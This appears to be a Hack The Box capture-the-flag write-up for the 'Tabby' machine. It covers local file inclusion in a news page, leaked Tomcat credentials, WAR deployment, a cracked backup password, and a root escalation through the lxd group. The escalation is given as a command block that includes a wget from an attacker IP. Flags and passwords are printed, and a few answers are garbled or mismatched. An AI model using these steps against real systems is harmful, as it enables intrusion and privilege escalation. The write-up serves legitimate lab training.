# ⚡ SecLabs Playbook: Tabby

![SecLabs](https://img.shields.io/badge/SecLabs-Offensive%20Playbook-0ea5e9?style=flat-square) ![Platform](https://img.shields.io/badge/Lab-Hack%20The%20Box-22c55e?style=flat-square) ![OS](https://img.shields.io/badge/OS-Linux-f97316?style=flat-square) ![Difficulty](https://img.shields.io/badge/Tier-Easy-8b5cf6?style=flat-square)

> **SecLabs Guides Field Runbook** — Step-by-step offensive playbook for **Tabby** (Hack The Box). Full interactive certification tracks and enterprise runbooks are available on **[seclabs-guides.pages.dev](https://seclabs-guides.pages.dev)**.

---

## 0x01 · Lab Blueprint

| Field | Value |
| :--- | :--- |
| **Machine** | `Tabby` |
| **Platform** | Hack The Box |
| **OS** | Linux |
| **Tier** | Easy |
| **CVE(s)** | N/A |
| **Initial Entry** | Public-Facing Network Service Exploitation |
| **Escalation Path** | Local Privilege Escalation |
| **Maintainer** | SecLabs Offensive Engineering |

---

## 0x02 · Kill-Chain Breakdown

| Stage | Phase | Focus |
| :---: | :--- | :--- |
| **01** | **Discovery** | Port scanning, daemon fingerprinting, and virtual-host/service mapping |
| **02** | **Enumeration** | Endpoint inspection, banner analysis, and credential/CVE discovery |
| **03** | **Foothold** | Public-Facing Network Service Exploitation |
| **04** | **Privilege Escalation** | Local Privilege Escalation |
| **05** | **Post-Exploitation** | Proof capture, lateral movement checks, and defensive validation |

---

## 0x03 · Execution Log & Evidence

> **Assessment Query / Target Milestone:** How many TCP ports are open on the remote host?

* **Observed Evidence / Output:** 3

![step_01.png](./images/step_01.png)

> **Assessment Query / Target Milestone:** What application is running on TCP 8080? (One word)

* **Observed Evidence / Output:** tomcat

![step_02.png](./images/step_02.png)

> **Assessment Query / Target Milestone:** Which link leads to the page containing the statement on recovering from the data breach?

* **Observed Evidence / Output:** [http://megahosting.htb/news.php?file=statement](http://megahosting.htb/news.php?file=statement)

![step_03.png](./images/step_03.png)

![step_06.png](./images/step_06.png)

> **Assessment Query / Target Milestone:** Which URL parameter of the news.php page is vulnerable to Local File Inclusion?

* **Observed Evidence / Output:** file

> **Assessment Query / Target Milestone:** Which system user has user id 1000 on Tabby?

* **Observed Evidence / Output:** ash

![step_05.png](./images/step_05.png)

> **Assessment Query / Target Milestone:** What is the full path of Apache Tomcat's configuration file which contains a list of user names, roles, and passwords.

* **Observed Evidence / Output:** /usr/share/tomcat9/etc/tomcat-users.xml

![step_06.png](./images/step_06.png)

> **Assessment Query / Target Milestone:** What is the password of the Apache Tomcat user `tomcat`?

* **Observed Evidence / Output:** `$3cureP4s5w0rd123!`

> **Assessment Query / Target Milestone:** What is the path on the webserver that leads to the text interface of the Host Manager app of Apache Tomcat?

* **Observed Evidence / Output:** /manger/text

![step_07.png](./images/step_07.png)

> **Assessment Query / Target Milestone:** Which command is used in the text interface of the Host Manager app of Apache Tomcat to deploy a new application archive (WAR) remotely?

* **Observed Evidence / Output:** deploy

![step_08.png](./images/step_08.png)

> **Assessment Query / Target Milestone:** What is the password for the file 16162020_backup.zip?

![step_09.png](./images/step_09.png)

![step_10.png](./images/step_10.png)

![step_11.png](./images/step_11.png)

![step_12.png](./images/step_12.png)

![step_13.png](./images/step_13.png)

> **Assessment Query / Target Milestone:** What is the password for the file `16162020_backup.zip`?

* **Observed Evidence / Output:** admin@it

![step_14.png](./images/step_14.png)

![step_15.png](./images/step_15.png)

![step_16.png](./images/step_16.png)

La contraseña sirve para abrir ash

**Submit the flag located in the ash user's home directory.**

* **Observed Evidence / Output:** 475c8383e7e1a49d52aaeaf37948cacd

![step_17.png](./images/step_17.png)

> **Assessment Query / Target Milestone:** Which interesting user group is the user ash a member of?

* **Observed Evidence / Output:** lxd

![step_18.png](./images/step_18.png)

> **Assessment Query / Target Milestone:** What is the command for listing the VM images present in `lxd`?

* **Observed Evidence / Output:** lxc image list

> **Assessment Query / Target Milestone:** Which flag needs to be set as `true` in the `lxc init` command in order to force the container to interact as `root` with the host filesystem?

* **Observed Evidence / Output:** security.privileged

> **Assessment Query / Target Milestone:** What is the command for listing the VM images present in lxd?

* **Observed Evidence / Output:** 5b3b483c29691d38c60d14e1962c559d

![step_19.png](./images/step_19.png)

![step_20.png](./images/step_20.png)

```jsx

git clone https://github.com/saghul/lxd-alpine-builder.git
cd lxd-alpine-builder/
./build-alpine

cd /home/ash
wget http://10.10.14.3:8000/alpine-v3.13-x86_64-20210218_0139.tar.gz
/snap/bin/lxd
cp alpine-v3.13-x86_64-20210218_0139.tar.gz ~/
lxc image import /home/ash/alpine-v3.13-x86_64-20210218_0139.tar.gz --alias ubuntutemp
lxc image list
lxc config device add ignite host-root disk source=/ path=/mnt/root recursive=true
lxc start ignite
lxc exec ignite -- /bin/sh
ls -l /mnt/root
```

---

## 0x04 · Hardening & Verification Matrix

| Vector | Remediation Control | Verification Command |
| :--- | :--- | :--- |
| **Public-Facing Network Service Exploitation** | Audit listening sockets via `ss -tulpn`, apply UFW / iptables rules, and patch daemon binaries. | `nmap -p- --open -T4 $TARGET_IP` |
| **Local Privilege Escalation** | Apply OS kernel security updates and implement centralized secret management. | `uname -r && apt-get -s upgrade | grep -i security` |

---

## 0x05 · MITRE ATT&CK Reference

| Tactic | Technique ID | Technique Name | Technical Application in Engagement |
| :--- | :--- | :--- | :--- |
| **Reconnaissance** | `T1595.002` | Active Scanning: Vulnerability Scanning | Automated and manual port scanning, banner grabbing, and service discovery |
| **Initial Access** | `T1190` | Exploit Public-Facing Application | Exploitation of exposed network/web service (Public-Facing Network Service Exploitation) |
| **Execution** | `T1059` | Command and Scripting Interpreter | Interactive reverse shell execution and remote command dispatch |
| **Privilege Escalation** | `T1068 / T1548` | Abuse Elevation Control Mechanism / Exploitation | Local elevation to administrative/root privileges (Local Privilege Escalation) |

---

### 🔐 Master Certification Runbooks (SecLabs Guides)

- 🌐 **Interactive Guides Portal:** [https://seclabs-guides.pages.dev](https://seclabs-guides.pages.dev)
- 🛒 **Instant License Store:** [https://seclabs-guides.myshoppex.io](https://seclabs-guides.myshoppex.io)
- 💬 **Telegram Support:** [@seclabs_support](https://t.me/seclabs_support)
